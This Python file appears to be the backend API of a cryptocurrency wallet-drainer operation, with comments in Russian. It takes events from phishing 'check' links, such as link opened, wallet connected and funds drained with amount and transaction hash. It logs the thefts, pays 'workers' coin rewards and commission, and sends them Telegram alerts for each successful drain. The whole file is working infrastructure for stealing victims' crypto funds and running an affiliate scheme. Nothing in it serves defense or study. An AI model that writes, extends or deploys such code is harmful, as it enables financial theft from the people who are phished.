import json, os, sys
from http.server import HTTPServer, BaseHTTPRequestHandler

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from database import db
from config import API_KEY, BOT_TOKEN

class API(BaseHTTPRequestHandler):
    def _send(self, data, code=200):
        self.send_response(code)
        self.send_header('Content-Type', 'application/json')
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()
        self.wfile.write(json.dumps(data).encode())

    def _read(self):
        length = int(self.headers.get('Content-Length', 0))
        return json.loads(self.rfile.read(length)) if length else {}

    def _ok(self):
        return self.headers.get('X-API-Key') == API_KEY

    def do_OPTIONS(self):
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET,POST,OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'X-API-Key,Content-Type')
        self.end_headers()

    def do_POST(self):
        if not self._ok():
            return self._send({"error": "key"}, 403)

        d = self._read()

        # ─── СОБЫТИЕ ПО ЧЕКУ ───
        if self.path == "/api/check-event":
            cid = d.get("check_id")
            event = d.get("event")
            data = d.get("data", {})

            check = db.get_check(cid)
            if not check:
                return self._send({"error": "check not found"}, 404)

            # Записываем событие
            db.add_check_event(cid, event, data)
            uid = check['user_id']

            # Начисляем монеты
            from config import COIN_REWARDS
            if event == "page_open":
                db.add_coins(uid, COIN_REWARDS["check_click"], "Переход по чеку")
            elif event in ("wallet_connect", "drain_success", "drain_completed"):
                db.add_coins(uid, COIN_REWARDS["check_earn"], "Активность по чеку")

            # Сохраняем в drainer_events
            if event in ("drain_success", "drain_completed", "drain_empty", "drain_error"):
                db.add_drainer_event(
                    event=event,
                    address=data.get("wallet", ""),
                    network=data.get("network", d.get("network", "unknown")),
                    amount=data.get("amount", 0),
                    token=data.get("currency", data.get("token", "")),
                    tx_hash=data.get("tx", data.get("txHash", ""))
                )

            # Отправляем уведомление воркеру в Telegram
            events_text = {
                'page_open': '🔗 Клиент открыл ссылку',
                'wallet_connect': '👛 Клиент подключил кошелёк',
                'drain_started': '🔄 Начат слив',
                'drain_success': f'✅ Слито: {data.get("amount",0)} {data.get("currency","")}',
                'drain_completed': f'🏁 Слив завершён! Всего: {data.get("total",0)}',
                'drain_empty': '❌ Кошелёк пустой',
                'drain_error': '⚠️ Ошибка при сливе',
            }
            msg = events_text.get(event, f'📡 {event}')
            
            try:
                import requests
                requests.post(
                    f'https://api.telegram.org/bot{BOT_TOKEN}/sendMessage',
                    json={
                        'chat_id': uid,
                        'text': f'<b>{msg}</b>\n\nЧек: <code>{cid[:8]}...</code>',
                        'parse_mode': 'HTML'
                    },
                    timeout=5
                )
            except:
                pass

            return self._send({"status": "ok"})

        # ─── ЗАРАБОТОК ───
        if self.path == "/api/earn":
            uid = d.get("user_id")
            amount = d.get("amount", 0)
            u = db.get_user(uid)
            if not u:
                return self._send({"error": "user not found"}, 404)
            commission = amount * u['percent'] / 100
            db.add_usdt(uid, commission, f"Заработок {amount}")
            return self._send({"status": "ok", "commission": commission})

        return self._send({"error": "endpoint"}, 404)

    def do_GET(self):
        if not self._ok():
            return self._send({"error": "key"}, 403)

        if self.path.startswith("/api/user/"):
            uid = int(self.path.split("/")[-1])
            u = db.get_user(uid)
            if u:
                return self._send({
                    "balance_usdt": u['balance_usdt'],
                    "balance_coins": u['balance_coins'],
                    "percent": u['percent']
                })
            return self._send({"error": "not found"}, 404)

        if self.path == "/api/stats":
            return self._send(db.get_drainer_stats())

        return self._send({"error": "endpoint"}, 404)


if __name__ == "__main__":
    print("API DRAINER на порту 8080")
    HTTPServer(("0.0.0.0", 8080), API).serve_forever()